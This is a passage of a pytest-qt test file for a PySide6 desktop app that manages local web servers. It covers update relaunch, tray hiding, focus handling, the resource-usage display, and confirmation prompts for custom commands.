    _offer(window, (0, 6, 0))
    window.open_update_window()
    dialog = window._update_dialog
    assert dialog is not None

    dialog.installed.emit(Path("/apps/LocalWebServerManager.AppImage"))
    waiter.runs()
    qtbot.waitUntil(lambda: not window.isVisible(), timeout=3000)

    assert waiter.targets == [Path("/apps/LocalWebServerManager.AppImage")]
    assert told == []
    assert not waiter.listened_to()


def test_the_window_works_while_the_relaunch_starts(
    qtbot, built, waiter: Waiter, told: list[str]
) -> None:
    """LWSM-1638. It waited up to ten seconds on its own thread, frozen. Now it
    says what is about to happen, and does not quit before it can."""
    window = _update_window(qtbot, built, check_on_start=False)
    window.show()
    qtbot.waitExposed(window)

    window._on_update_installed(Path("/apps/x.AppImage"))
    qtbot.wait(50)

    assert window.isVisible(), "it quit with the relaunch still in its own unit"
    assert "about to reopen" in message_of(window)
    waiter.runs()
    qtbot.waitUntil(lambda: not window.isVisible(), timeout=3000)
    assert told == []


@pytest.mark.parametrize("how", ["ended", "silent"])
def test_a_relaunch_nobody_heard_tells_the_user_to_open_the_app(
    qtbot, built, waiter: Waiter, monkeypatch, caplog, how: str
) -> None:
    """LWSM-1638. The app closes all the same, and may not come back: with
    nothing heard it only wrote that to its log."""
    from PySide6.QtWidgets import QMessageBox

    shown: list[tuple[str, bool]] = []

    def capture(box: QMessageBox) -> int:
        shown.append((box.text(), window.isVisible()))
        return QMessageBox.StandardButton.Ok

    monkeypatch.setattr(QMessageBox, "exec", capture)
    if how == "silent":
        monkeypatch.setattr(update, "RELAUNCH_READY_SECONDS", 0.05)
    window = _update_window(qtbot, built, check_on_start=False)
    window.show()
    qtbot.waitExposed(window)

    window._on_update_installed(Path("/apps/x.AppImage"))
    if how == "ended":
        waiter.ends()
    qtbot.waitUntil(lambda: not window.isVisible(), timeout=3000)

    assert len(shown) == 1, "nobody was told"
    text, still_open = shown[0]
    assert "Open Local Web Server Manager again" in text
    assert still_open, "the message was raised with the window already gone"
    assert not waiter.listened_to()


@pytest.mark.parametrize("how", ["close", "shutdown"])
def test_closing_while_the_relaunch_starts_ends_the_wait(
    qtbot, built, waiter: Waiter, told: list[str], monkeypatch, how: str
) -> None:
    """Nothing is said, or done, by a window that has gone."""
    monkeypatch.setattr(update, "RELAUNCH_READY_SECONDS", 0.05)
    window = _update_window(qtbot, built, check_on_start=False)
    window.show()
    qtbot.waitExposed(window)
    quits: list[None] = []

    window._on_update_installed(Path("/apps/x.AppImage"))
    getattr(window, how)()
    window.quit_requested.connect(lambda: quits.append(None))
    waiter.ends()
    qtbot.wait(150)

    assert told == []
    assert quits == []
    assert not waiter.listened_to()


def test_a_relaunch_that_cannot_start_says_so_and_still_closes(
    qtbot, built, release_key, monkeypatch
) -> None:
    """The new file is installed, so closing is still right, but the app must
    not simply vanish: the user is told to open it again (LWSM-1603, review
    row 13.2). Told while the window is still there to read it over."""
    from PySide6.QtWidgets import QMessageBox

    def refuse(_target) -> None:
        raise OSError(2, "No such file or directory: '/bin/sh'")

    monkeypatch.setattr(update, "relaunch", refuse)
    told: list[tuple[str, bool]] = []

    def capture(box: QMessageBox) -> int:
        told.append((box.text(), window.isVisible()))
        return QMessageBox.StandardButton.Ok

    monkeypatch.setattr(QMessageBox, "exec", capture)
    window = _update_window(qtbot, built, check_on_start=False)
    window.show()
    qtbot.waitExposed(window)
    _offer(window, (0, 6, 0))
    window._on_update_installed(Path("/apps/x.AppImage"))

    assert len(told) == 1, "a relaunch that could not start was not reported"
    text, shown = told[0]
    assert "open" in text.lower() and "again" in text.lower(), text
    assert shown, "the message was raised with the window already gone"
    assert not window.isVisible()


def test_an_installed_update_quits_even_with_a_tray(
    qtbot, built, waiter: Waiter
) -> None:
    """Hidden in the tray, this copy would answer the relaunch's single-instance
    check, and the new copy would exit (LWSM-1017). Not visible is not enough:
    a hidden window is not visible either."""
    window = _update_window(qtbot, built, check_on_start=False)
    window.set_hides_to_tray(True)
    window.show()
    qtbot.waitExposed(window)

    with qtbot.waitSignal(window.quit_requested, timeout=1000):
        window._on_update_installed(Path("/apps/x.AppImage"))
        waiter.runs()


class _Editor(QDialog):
    """A window with unsaved changes, whose question is answered by `keep`."""

    keep = True

    def reject(self) -> None:
        if not self.keep:
            super().reject()


def test_quit_leaves_the_app_open_where_the_user_keeps_editing(qtbot, built) -> None:
    """The tray's Quit reaches an app with Preferences open. "Keep editing" was
    asked with the main window already gone, and the app then quit all the same,
    with what the user chose to keep."""
    window = _update_window(qtbot, built, check_on_start=False)
    window.set_hides_to_tray(True)
    window.show()
    qtbot.waitExposed(window)
    quits: list[int] = []
    window.quit_requested.connect(lambda: quits.append(1))
    outer, inner = _Editor(window), _Editor(window)
    outer.keep = False
    for dialog in (outer, inner):
        dialog.open()
        qtbot.waitExposed(dialog)

    window.request_quit()

    assert (window.isVisible(), inner.isVisible(), quits) == (True, True, [])
    window.close()
    assert not window.isVisible()
    assert window._hidden_in_tray, "the quit given up still ended the next close"

    inner.keep = False
    window.request_quit()

    assert (outer.isVisible(), inner.isVisible(), quits) == (False, False, [1])


@pytest.mark.parametrize("heard", ["runs", "ends"])
def test_an_update_does_not_quit_over_what_the_user_keeps_editing(
    qtbot, built, waiter: Waiter, told: list[str], heard: str
) -> None:
    """The app no longer reopens then, so it takes back that it is about to, and
    does not say that it will close."""
    window = _update_window(qtbot, built, check_on_start=False)
    window.show()
    qtbot.waitExposed(window)
    dialog = _Editor(window)
    dialog.open()
    qtbot.waitExposed(dialog)

    window._on_update_installed(Path("/apps/x.AppImage"))
    getattr(waiter, heard)()
    qtbot.waitUntil(lambda: not waiter.listened_to())

    assert window.isVisible() and dialog.isVisible()
    assert told == []
    assert "about to" not in window._banner_text.text()
    assert "next time" in window._banner_text.text()
    dialog.keep = False
    dialog.close()


# --- LWSM-1017: closing hides to the tray; Quit quits -------------------------


def test_with_a_tray_closing_hides_and_still_remembers_the_geometry(
    qtbot, built
) -> None:
    stored: list[tuple[Rect | None, bool, bool]] = []
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        save_geometry=lambda rect, maximized, known: stored.append(
            (rect, maximized, known)
        ),
    )
    window.set_hides_to_tray(True)
    quits: list[int] = []
    window.quit_requested.connect(lambda: quits.append(1))

    assert not window.close(), "the close was accepted, so the window is gone"

    assert not window.isVisible()
    assert len(stored) == 1, "hiding did not save the geometry"
    assert quits == []

    # Shown again from the tray, its next hide saves again.
    with qtbot.waitExposed(window):
        window.show()
    window.close()
    assert len(stored) == 2, "a window shown again stopped saving its geometry"

    # Quit from the tray: the window is hidden, and what hiding saved stands.
    window.request_quit()
    assert len(stored) == 2, "a quit while hidden saved the geometry again"
    assert quits == [1]


@pytest.mark.parametrize("route", ["icon", "menu"])
def test_a_hide_from_the_tray_is_a_hide_to_the_tray(qtbot, built, route) -> None:
    """The tray's click and its Hide window hid the window directly, so it
    was never marked hidden in the tray: a question from the tray was then
    asked with no window on screen, and Quit saved the geometry of a hidden
    window (LWSM-1595, review rows 15.1 and 15.2). Both now hide as the close
    button does: the geometry saved while the window is still on screen."""
    from PySide6.QtGui import QIcon
    from PySide6.QtWidgets import QSystemTrayIcon

    from lwsm.tray import Tray

    stored: list[tuple[Rect | None, bool, bool]] = []
    visible_when_saved: list[bool] = []
    window = geometry_window(
        qtbot,
        built,
        two_rows(),
        save_geometry=lambda rect, maximized, known: (
            stored.append((rect, maximized, known)),
            visible_when_saved.append(window.isVisible()),
        ),
    )
    window.set_hides_to_tray(True)
    tray = Tray(
        window,
        window._controller,
        QIcon(),
        lambda: None,
        window.request_quit,
        window.stop_all,
        window.can_stop_all,
    )

    if route == "icon":
        tray.icon.activated.emit(QSystemTrayIcon.ActivationReason.Trigger)
    else:
        tray.hide_action.trigger()

    assert not window.isVisible()
    assert window._hidden_in_tray, "a tray hide left the window unmarked"
    assert visible_when_saved == [True], "the geometry was not saved on screen"

    window.request_quit()
    assert len(stored) == 1, "Quit saved a hidden window's geometry again"


def test_the_first_hide_ever_says_so_once_and_remembers_it(qtbot, built) -> None:
    saved: list[bool] = []
    window = geometry_window(
        qtbot, built, two_rows(), save_tray_notice_shown=saved.append
    )
    window.set_hides_to_tray(True)
    notices: list[int] = []
    window.first_hidden_to_tray.connect(lambda: notices.append(1))

    window.close()
    with qtbot.waitExposed(window):
        window.show()
    window.close()

    assert notices == [1], "the notice was not shown exactly once"
    assert saved == [True], "that it was shown was not remembered"


def test_a_notice_shown_in_an_earlier_run_is_not_shown_again(qtbot, built) -> None:
    window = geometry_window(qtbot, built, two_rows(), tray_notice_shown=True)
    window.set_hides_to_tray(True)
    notices: list[int] = []
    window.first_hidden_to_tray.connect(lambda: notices.append(1))

    window.close()

    assert notices == []


def test_without_a_tray_closing_closes(qtbot, built) -> None:
    window = geometry_window(qtbot, built, two_rows())
    assert window.close()


def test_file_quit_quits_even_with_a_tray(qtbot, built) -> None:
    window = geometry_window(qtbot, built, two_rows())
    window.set_hides_to_tray(True)
    window.hide()

    with qtbot.waitSignal(window.quit_requested, timeout=1000):
        window._quit_action.trigger()


# --- LWSM-1541: focus when the focused project row leaves the list ------------


def _focused_name(window) -> str:
    focused = window.focusWidget()
    if focused is window._filter:
        return "filter"
    row = next(
        (r for r in rows_of(window) if r is focused or r.isAncestorOf(focused)), None
    )
    return "nothing" if row is None else row._name.text().split(" (")[0]


def _focus_window(qtbot, built, tmp_path, names):
    window, controller = rescan_window(
        qtbot,
        built,
        [record(name, 5001 + n) for n, name in enumerate(names)],
        tmp_path,
        FakeScanResult(),
        saves=[],
    )
    with qtbot.waitExposed(window):
        window.show()
    with qtbot.waitActive(window):
        window.activateWindow()
    return window, controller


def _remove_row(window, controller, how: str, name: str) -> None:
    path = Path(f"/srv/{name}")
    if how == "rescan":
        controller.set_records([r for r in controller.records() if r.path != path])
        controller.poll_once()
    else:
        window.set_project_hidden(path, True)


@pytest.mark.parametrize("how", ["rescan", "hide"])
@pytest.mark.parametrize(
    ("gone", "lands"),
    [("a", "b"), ("b", "c"), ("c", "b")],
    ids=["first", "mid", "last"],
)
def test_focus_leaving_a_removed_row_goes_to_the_next_row_else_the_previous(
    qtbot, built, tmp_path, how, gone, lands
) -> None:
    """Measured: Qt picks the next row, but past the last row it wraps to the
    filter box at the top, away from a magnifier's view of the list's end."""
    window, controller = _focus_window(qtbot, built, tmp_path, ["a", "b", "c"])
    row_named(window, gone).setFocus()
    assert _focused_name(window) == gone, "the fixture must focus the row"

    _remove_row(window, controller, how, gone)

    assert _focused_name(window) == lands
    window.shutdown()


@pytest.mark.parametrize("how", ["rescan", "hide"])
def test_focus_on_a_button_inside_the_removed_row_moves_too(
    qtbot, built, tmp_path, how
) -> None:
    window, controller = _focus_window(qtbot, built, tmp_path, ["a", "b", "c"])
    row_named(window, "c").start_button.setFocus()
    assert row_named(window, "c").start_button.hasFocus(), "the fixture"

    _remove_row(window, controller, how, "c")

    assert _focused_name(window) == "b"
    window.shutdown()


@pytest.mark.parametrize("how", ["rescan", "hide"])
def test_focus_leaving_the_only_row_goes_to_the_filter_box(
    qtbot, built, tmp_path, how
) -> None:
    window, controller = _focus_window(qtbot, built, tmp_path, ["a"])
    row_named(window, "a").setFocus()

    _remove_row(window, controller, how, "a")

    assert _focused_name(window) == "filter"
    window.shutdown()


def test_focus_skips_rows_the_filter_has_hidden(qtbot, built, tmp_path) -> None:
    """The neighbour must be one the user can see."""
    window, controller = _focus_window(qtbot, built, tmp_path, ["api", "app", "zed"])
    window._filter.setText("ap")
    row_named(window, "app").setFocus()
    assert _focused_name(window) == "app", "the fixture must focus the row"

    _remove_row(window, controller, "hide", "app")

    assert _focused_name(window) == "api"
    window.shutdown()


def test_focus_leaving_a_dropped_row_skips_a_row_the_user_hid(
    qtbot, built, tmp_path
) -> None:
    window, controller = _focus_window(qtbot, built, tmp_path, ["a", "b", "c"])
    window.set_project_hidden(Path("/srv/b"), True)
    row_named(window, "c").setFocus()
    assert _focused_name(window) == "c", "the fixture must focus the row"

    _remove_row(window, controller, "rescan", "c")

    assert _focused_name(window) == "a"
    window.shutdown()


def test_a_merge_on_a_window_without_a_projects_file_still_reaches_the_controller(
    qtbot, built
) -> None:
    """12.1 (LWSM-1570): `_apply_merge` returned before `set_records` when there
    was no projects file, the shape `_write_records` was fixed for in
    LWSM-1282. The save needs a file; the in-memory update does not."""
    window, controller = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    assert window._projects_file is None, "precondition"

    window._apply_merge(
        registry.MergeResult([record("a", 5005), record("b", 5006)], [], {}),
        "merged",
        "rescan",
    )

    assert [row.name for row in controller.rows()] == ["a", "b"]
    window.shutdown()


def test_a_second_update_check_replaces_the_first_instead_of_doubling_it(
    qtbot, built, monkeypatch
) -> None:
    """12.4 (LWSM-1570): both checks stayed connected, so one reply was offered
    twice."""
    from lwsm.update_fetch import Download

    window = _update_window(qtbot, built)
    monkeypatch.setattr(Download, "start", lambda self: None)
    window.check_for_updates(manual=True)
    first = window._update_check
    assert first is not None
    offers: list[object] = []
    monkeypatch.setattr(
        window, "on_update_releases", lambda releases, manual: offers.append(releases)
    )
    window.check_for_updates(manual=True)
    second = window._update_check
    assert second is not first

    first.found.emit([])
    second.found.emit([])

    assert len(offers) == 1, "the replaced check still answered"


def test_the_tree_stop_table_clips_a_long_command_like_the_disclosure(
    qtbot, built, monkeypatch
) -> None:
    """19.1: the table showed `member.cmdline` unclipped."""
    from PySide6.QtWidgets import QDialog, QTableWidget

    from lwsm.foreign import Member, Tree
    from lwsm.mainwindow import MAX_COMMAND_CHARS, _shown_command

    shown: list[QDialog] = []

    def fake_exec(dialog) -> int:
        shown.append(dialog)
        return QDialog.DialogCode.Rejected

    monkeypatch.setattr(QDialog, "exec", fake_exec)
    controller = build_controller(built, [record("theirs", 6006)], FakeProbe(6006))
    window = MainWindow(controller, Theme.default(), [])
    qtbot.addWidget(window)
    long = "node " + "x" * (3 * MAX_COMMAND_CHARS)
    tree = Tree(
        members=(Member(pid=9999, started=0.0, exe="/bin/node", cmdline=long),),
        handles=(),
    )

    window._confirm_tree_dialog(Path("/srv/theirs"), tree, 0)

    table = shown[0].findChild(QTableWidget)
    cell = table.item(0, 3).text()
    assert cell == _shown_command(long)
    assert len(cell) <= MAX_COMMAND_CHARS


# --- LWSM-1035: restore last session, and stop all ----------------------------


def _row(name: str) -> types.SimpleNamespace:
    return types.SimpleNamespace(name=name, path=Path(f"/srv/{name}"))


def _hidden_in_the_tray(qtbot, built, **kwargs) -> tuple[MainWindow, list[int]]:
    """A shown window closed into the tray, brought back by a spy that shows it."""
    window = geometry_window(qtbot, built, two_rows(), tray_notice_shown=True, **kwargs)
    window.set_hides_to_tray(True)
    window.close()
    assert not window.isVisible()
    brought: list[int] = []

    def bring_forward() -> None:
        brought.append(1)
        window.show()

    window.set_bring_forward(bring_forward)
    return window, brought


def test_stop_all_asks_once_naming_what_it_stops_and_what_it_leaves(
    qtbot, built, monkeypatch
) -> None:
    asked: list[tuple[list[str], list[str]]] = []
    answer = [False]

    def confirm(names: list[str], left: list[str]) -> bool:
        asked.append((names, left))
        return answer[0]

    window = geometry_window(qtbot, built, two_rows(), confirm_stop_all=confirm)
    controller = window._controller
    stopped: list[list[Path]] = []
    monkeypatch.setattr(
        controller, "stop_all_split", lambda: ([_row("a"), _row("c")], [_row("b")])
    )
    monkeypatch.setattr(
        controller, "stop_all", lambda paths: stopped.append(list(paths))
    )
    controller.projects_changed.emit()

    window.stop_all_button.click()
    assert asked == [(["a", "c"], ["b"])]
    assert stopped == [], "a No still stopped something"

    answer[0] = True
    window.stop_all()
    assert stopped == [[Path("/srv/a"), Path("/srv/c")]]

    monkeypatch.setattr(controller, "stop_all_split", lambda: ([], [_row("b")]))
    window.stop_all()
    assert len(asked) == 2, "Stop all asked with nothing to stop"


def test_the_stop_all_button_is_enabled_only_while_something_would_stop(
    qtbot, built, monkeypatch
) -> None:
    window = geometry_window(qtbot, built, two_rows())
    controller = window._controller
    assert not window.stop_all_button.isEnabled(), "enabled with nothing running"
    assert window.stop_all_button.text() == "Stop &all"

    monkeypatch.setattr(controller, "stop_all_split", lambda: ([_row("a")], []))
    controller.projects_changed.emit()
    assert window.stop_all_button.isEnabled()


def test_the_restore_question_starts_each_on_yes_and_nothing_on_no(
    qtbot, built, monkeypatch
) -> None:
    asked: list[list[str]] = []
    answer = [False]

    def ask(names: list[str]) -> bool:
        asked.append(names)
        return answer[0]

    window = geometry_window(qtbot, built, two_rows(), ask_restore=ask)
    controller = window._controller
    started: list[Path] = []
    monkeypatch.setattr(controller, "start_project", started.append)
    paths = (Path("/srv/b"), Path("/srv/gone"), Path("/srv/a"))

    controller.restore_offered.emit(paths)
    qtbot.waitUntil(lambda: bool(asked), timeout=1000)
    assert asked == [["b", "a"]], "the question did not name what it starts"
    assert started == []

    answer[0] = True
    controller.restore_offered.emit(paths)
    qtbot.waitUntil(lambda: len(asked) == 2, timeout=1000)
    assert started == [Path("/srv/b"), Path("/srv/a")]


def test_a_question_raised_with_the_window_hidden_shows_it_first(
    qtbot, built, monkeypatch
) -> None:
    """`design-accessibility.md`: a confirmation raised with the window hidden
    in the tray shows the window before the dialog, so it lands over the list.
    All three questions that can come while it is hidden: Stop all from the
    tray, the restore offer, and a trust prompt a restored start raises."""
    seen: list[tuple[str, bool]] = []

    def asked(what: str, answer: bool) -> Callable[..., bool]:
        def record_visibility(*_args: object) -> bool:
            seen.append((what, window.isVisible()))
            return answer

        return record_visibility

    window, brought = _hidden_in_the_tray(
        qtbot,
        built,
        confirm_stop_all=asked("stop all", False),
        ask_restore=asked("restore", False),
        confirm=asked("trust", False),
    )
    monkeypatch.setattr(window._controller, "stop_all_split", lambda: ([_row("a")], []))

    for ask in (
        window.stop_all,
        lambda: window._offer_restore((Path("/srv/a"),)),
        lambda: window._ask_to_trust(
            Path("/srv/a"), Refusal(resolved="/srv/a/start.sh", argv=("./start.sh",))
        ),
    ):
        ask()
        window.close()

    assert seen == [("stop all", True), ("restore", True), ("trust", True)]
    assert brought == [1, 1, 1]


def test_a_question_with_the_window_on_screen_does_not_bring_it_forward(
    qtbot, built
) -> None:
    window = geometry_window(qtbot, built, two_rows(), ask_restore=lambda _names: False)
    brought: list[int] = []
    window.set_bring_forward(lambda: brought.append(1))

    window._offer_restore((Path("/srv/a"),))

    assert brought == []


# --- LWSM-1556: a running row shows its server's CPU and memory ---------------


FIGURE = Usage(cpu_percent=3.0, rss_bytes=142_000_000)


def running_with(view, usage):
    return dataclasses.replace(view, status=ProjectStatus.RUNNING, usage=usage)


@pytest.mark.parametrize(
    ("usage", "shown"),
    [
        (FIGURE, "CPU 3% · 142 MB"),
        # A rate needs two samples; the first has memory alone.
        (Usage(cpu_percent=None, rss_bytes=142_000_000), "142 MB"),
        (Usage(cpu_percent=212.6, rss_bytes=1_234_000_000), "CPU 213% · 1.2 GB"),
        (Usage(cpu_percent=0.4, rss_bytes=999_499_999), "CPU 0% · 999 MB"),
    ],
)
def test_the_figure_reads_as_cpu_then_memory(usage, shown) -> None:
    assert mainwindow.usage_text(usage) == shown


def test_the_figure_is_painted_in_the_room_after_the_port(qtbot, built) -> None:
    """Painted, not a label, and in the room the port cell keeps at its far
    end, so it sits after the port text rather than over it."""
    window, controller = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    row = rows_of(window)[0]
    view = controller.rows()[0]
    row.update_from(running_with(view, None))
    bare = row._port.grab().toImage()

    row.update_from(running_with(view, FIGURE))
    painted = row._port.grab().toImage()

    assert row._port.usage() == "CPU 3% · 142 MB"
    room_starts = row._port.width() - row._port.usage_reserve()
    assert room_starts >= row._port.text_width(), "the room overlaps the port"
    changed = [
        x
        for y in range(bare.height())
        for x in range(bare.width())
        if bare.pixel(x, y) != painted.pixel(x, y)
    ]
    assert changed, "nothing was painted"
    assert min(changed) >= room_starts, "the figure was painted over the port"


def test_the_whole_figure_is_in_the_tooltip_and_the_cells_description(
    qtbot, built
) -> None:
    """The figure is elided where the column is narrow, and a magnifier user
    has only the tooltip to read the rest from (LWSM-1600)."""
    window, controller = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    row = rows_of(window)[0]
    view = controller.rows()[0]
    row.update_from(running_with(view, None))
    assert "CPU" not in row._port.toolTip()
    before = row._port.accessibleDescription()

    row.update_from(running_with(view, FIGURE))

    assert "CPU 3% · 142 MB" in row._port.toolTip()
    # Beside what the port was already described as, not instead (LWSM-1637).
    assert row._port.accessibleDescription() == f"{before}\nCPU 3% · 142 MB"
    assert "CPU" not in row._port.accessibleName(), "it would re-announce each poll"


def test_the_state_column_shrinks_back_after_it_was_widened(qtbot, built) -> None:
    """Its width is read from the text, not the label's size hint, which under
    the window's style sheet rises to the fixed width just applied (LWSM-1600)."""
    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    row = rows_of(window)[0]
    natural = row.natural_widths()
    row.apply_column_widths((natural[0] + 300, natural[1], natural[2]))

    assert row.natural_widths()[0] == natural[0]


def test_the_figure_is_neither_a_child_nor_announced(
    qtbot, built, announcements
) -> None:
    """It changes every poll. As a label it would be heard every second, or as
    an unnamed child on a stopped row (LWSM-1071); in the row's name it would
    re-announce the row every second (INV-22)."""
    window, controller = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    row = rows_of(window)[0]
    view = running_with(controller.rows()[0], FIGURE)
    row.update_from(view)
    children = accessible_children(row)
    announcements.clear()

    for percent in (40.0, 90.0, 7.0):
        row.update_from(running_with(view, Usage(percent, FIGURE.rss_bytes)))

    assert announcements == [], f"{len(announcements)} announcements for a figure"
    assert accessible_children(row) == children
    assert not any("CPU" in name or "MB" in name for name in children), children


def test_every_row_keeps_the_room_so_the_buttons_line_up(qtbot, built) -> None:
    """A stopped row keeps the same room, so starting a server moves nothing."""
    window, controller = window_for(
        qtbot, built, [record("a", 5005), record("b", 6006)], FakeProbe(5005)
    )
    window.show()
    first, second = rows_of(window)
    first.update_from(running_with(controller.rows()[0], FIGURE))
    window._sync_rows()
    qtbot.wait(10)

    assert second._view.usage is None
    assert first.open_button.x() == second.open_button.x()
    for row in (first, second):
        assert row._port.width() >= (row._port.text_width() + row._port.usage_reserve())


def test_the_window_is_never_narrower_than_a_row_with_its_figure(qtbot, built) -> None:
    """The user asked for the window to widen to fit the figure: at its
    minimum width every button is still inside it."""
    window, controller = window_for(
        qtbot,
        built,
        [record("customer-dashboard-frontend-v2", 5005)],
        FakeProbe(5005),
    )
    with qtbot.waitExposed(window):
        window.show()
    row = rows_of(window)[0]
    row.update_from(running_with(controller.rows()[0], FIGURE))
    window.resize(window.minimumSize())
    qtbot.waitUntil(lambda: window.width() == window.minimumWidth(), timeout=2000)

    right = row.open_button.mapTo(window, row.open_button.rect().topRight()).x()
    assert right < window.width()


def test_a_language_change_re_measures_the_figures_room(qtbot, built) -> None:
    """The room is measured from translated words, so a longer translation
    must widen it, or the figure is cut short in that language."""
    from PySide6.QtCore import QCoreApplication, QEvent, QTranslator
    from PySide6.QtWidgets import QApplication

    class Wordy(QTranslator):
        def translate(self, context, sourceText, _disambiguation=None, n=-1) -> str:
            if sourceText == "CPU %1%":
                return "Processor load %1%"
            return sourceText

        def isEmpty(self) -> bool:
            return False

    window, _ = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    row = rows_of(window)[0]
    before = row._port.usage_reserve()
    translator = Wordy()
    app = QCoreApplication.instance()
    assert app.installTranslator(translator)
    try:
        # By hand, as `test_a_translator_installed_later_reaches_an_existing_row`
        # says why.
        QApplication.sendEvent(window, QEvent(QEvent.Type.LanguageChange))

        assert row._port.usage_reserve() > before
    finally:
        app.removeTranslator(translator)


# --- LWSM-1029: custom actions in the row's menu -------------------------------


def _action_text(**fields: object) -> str:
    from lwsm.configfile import canonical_json

    return canonical_json(fields)


def _entries(row: ProjectRow) -> list:
    """The row's custom entries, in menu order: what a right-click shows."""
    return row.custom_entries()


def _command_window(qtbot, built, tmp_path: Path, answers: list[bool], asked: list):
    """A real supervisor and trust file over a project whose one command marks
    a file, and a window whose question answers from `answers`."""
    from lwsm.stores import TrustStore
    from lwsm.supervisor import Supervisor

    project = tmp_path / "proj"
    project.mkdir()
    (project / "mark.py").write_text(
        "import pathlib\npathlib.Path('ran').write_text('x')\n", encoding="utf-8"
    )
    argv = [sys.executable, "mark.py", "--all"]
    rec = dataclasses.replace(
        record("proj", None),
        path=project,
        actions=(_action_text(label="Mark", kind="run_command", argv=argv),),
    )
    trust_path = tmp_path / "trust.json"
    supervisor = Supervisor(
        FakeProbe(), log_dir=tmp_path / "logs", trust=TrustStore(trust_path)
    )
    controller = ProjectController([rec], FakeProbe(), supervisor)
    built.append(controller)

    def confirm_command(path: Path, shown: tuple[str, ...]) -> bool:
        asked.append(shown)
        return answers.pop(0)

    window = MainWindow(
        controller, Theme.default(), [], confirm_command=confirm_command
    )
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    return window, controller, supervisor, project, tuple(argv), trust_path


@pytest.mark.integration
def test_an_unconfirmed_command_runs_only_after_run(qtbot, built, tmp_path) -> None:
    """INV-9 of LWSM-1029: Cancel starts nothing and confirms nothing; a
    script changed after confirming asks again; so does a dropped fingerprint."""
    answers: list[bool] = []
    asked: list = []
    window, controller, supervisor, project, argv, trust_path = _command_window(
        qtbot, built, tmp_path, answers, asked
    )
    try:
        entry = _entries(window._rows[project])[0]

        answers.append(False)
        entry.trigger()
        assert asked == [argv]
        assert not (project / "ran").exists()
        assert not trust_path.exists() or "commands" not in json.loads(
            trust_path.read_text()
        )
        assert not supervisor.action_running(project)

        answers.append(True)
        with qtbot.waitSignal(controller.command_finished, timeout=10000):
            entry.trigger()
        assert (project / "ran").exists()
        (project / "ran").unlink()

        # Confirmed: no question the second time.
        with qtbot.waitSignal(controller.command_finished, timeout=10000):
            entry.trigger()
        assert len(asked) == 2
        (project / "ran").unlink()

        # The script's bytes changed: asked again, and Cancel runs nothing.
        (project / "mark.py").write_text(
            "import pathlib\npathlib.Path('ran').write_text('y')\n", encoding="utf-8"
        )
        answers.append(False)
        entry.trigger()
        assert len(asked) == 3
        assert not (project / "ran").exists()

        # trust.json edited to drop every command: asked again at next launch.
        document = json.loads(trust_path.read_text())
        document.pop("commands", None)
        trust_path.write_text(json.dumps(document))
        from lwsm.stores import TrustStore

        supervisor.trust = TrustStore(trust_path)
        answers.append(False)
        entry.trigger()
        assert len(asked) == 4
        assert not (project / "ran").exists()
    finally:
        supervisor.close()


def test_the_command_question_defaults_to_cancel(qtbot, built, monkeypatch) -> None:
    """INV-9 of LWSM-1029: Enter, Escape and closing all mean Cancel."""
    window, _ = window_for(qtbot, built, [record("a", None)], FakeProbe())
    dialog = asked_dialog(
        monkeypatch,
        lambda: window._confirm_command_dialog(Path("/srv/a"), ("python3", "x y.py")),
    )

    assert dialog.reject_button.isDefault()
    assert dialog.reject_button.text() == "&Cancel"
    assert dialog.accept_button.text() == "&Run"
    text = dialog.view.toPlainText()
    assert "python3 'x y.py'" in text
    assert "\n/srv/a\n" in text, "the folder it runs in is not named"


def _row_with(actions: tuple[str, ...], **view: object) -> ProjectRow:
    from lwsm.controller import RowView

    fields = {
        "path": Path("/srv/a"),
        "name": "a",
        "effective_port": 5005,
        "status": ProjectStatus.STOPPED,
        "actions": actions,
    }
    fields.update(view)
    return ProjectRow(RowView(**fields), Theme.default())


THREE = (
    _action_text(label="A&B", kind="open_file", path="a.md", needs_server=True),
    _action_text(
        label="Page", kind="open_url", url="http://localhost/", with_port=True
    ),
    _action_text(label="Go", kind="run_command", argv=["true"]),
    "not json",
)


def test_an_entry_shows_its_label_with_no_mnemonic(qtbot) -> None:
    """INV-12 of LWSM-1029: `A&B` is drawn as A&B, not AB with B underlined."""
    row = _row_with(THREE)
    qtbot.addWidget(row)

    texts = [entry.text() for entry in _entries(row)]

    assert texts == ["A&&B", "Page", "Go"], (
        "a broken action reached the menu, or & was kept"
    )
    menu = [action for action in row.actions() if not action.isSeparator()]
    assert menu[-1] is row.custom_actions_action, "Custom actions… is not last"


def test_every_fixed_row_menu_entry_has_its_own_letter(qtbot) -> None:
    """LWSM-1623. "&Ask before starting again" and "Check that the site
    &answers" both took A, so the key moved between them instead of choosing.
    The user's own entries carry no letter (LWSM-1029 INV-12), so only the
    fixed ones are compared.

    Dies on any two fixed entries sharing a letter."""
    import re

    row = _row_with(())
    qtbot.addWidget(row)
    custom = {entry for entry, _ in row._custom_entries}
    letters = [
        match.group(1).lower()
        for action in row.actions()
        if not action.isSeparator() and action not in custom
        for match in [re.search(r"&([^&])", action.text())]
        if match
    ]

    assert len(letters) == len(set(letters)), letters


def test_entries_are_disabled_exactly_when_the_spec_says(qtbot) -> None:
    """INV-12 of LWSM-1029: needs-server on a stopped row, no port, a command
    running."""
    from lwsm.controller import RowView

    row = _row_with(THREE)
    qtbot.addWidget(row)
    view = row._view
    assert [entry.isEnabled() for entry in _entries(row)] == [False, False, True]

    row.update_from(
        dataclasses.replace(view, status=ProjectStatus.RUNNING, open_port=5005)
    )
    assert [entry.isEnabled() for entry in _entries(row)] == [True, True, True]

    row.update_from(
        dataclasses.replace(view, status=ProjectStatus.RUNNING, open_port=None)
    )
    assert [entry.isEnabled() for entry in _entries(row)] == [True, False, True]

    row.update_from(
        dataclasses.replace(
            view, status=ProjectStatus.RUNNING, open_port=5005, action_running=True
        )
    )
    assert [entry.isEnabled() for entry in _entries(row)] == [True, True, False]
    assert isinstance(view, RowView)


def test_the_entries_are_not_rebuilt_while_the_actions_are_unchanged(qtbot) -> None:
    """§ 4.5: an open menu is not rebuilt under the user on each poll."""
    row = _row_with(THREE)
    qtbot.addWidget(row)
    before = _entries(row)

    row.update_from(dataclasses.replace(row._view, status=ProjectStatus.RUNNING))

